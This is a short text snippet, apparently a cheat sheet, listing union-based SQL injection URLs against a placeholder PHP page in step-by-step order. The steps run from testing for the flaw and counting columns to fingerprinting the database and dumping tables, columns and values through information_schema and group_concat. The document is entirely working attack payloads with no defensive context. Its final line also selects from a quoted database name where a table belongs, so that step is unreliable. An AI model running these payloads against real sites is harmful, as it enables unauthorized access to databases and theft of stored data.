```text
example.com/main.php?id=12'
example.com/main.php?id=12' order by 4--+
example.com/main.php?id=12' group by 4--+
example.com/main.php?id=12' union select 1,2,3,4--+
example.com/main.php?id=12' union select 1,version(),3,4--+
example.com/main.php?id=12' union select 1,database(),3,4--+
example.com/main.php?id=12' union select 1,group_concat(table_name),3,4 from information_schema.tables where table_schema='<database_name>'--+
example.com/main.php?id=12' union select 1,group_concat(column_name),3,4 from information_schema.columns where table_name='<table_name>'--+
example.com/main.php?id=12' union select 1,group_concat(<column_name>),3,4 from '<database_name>'--+
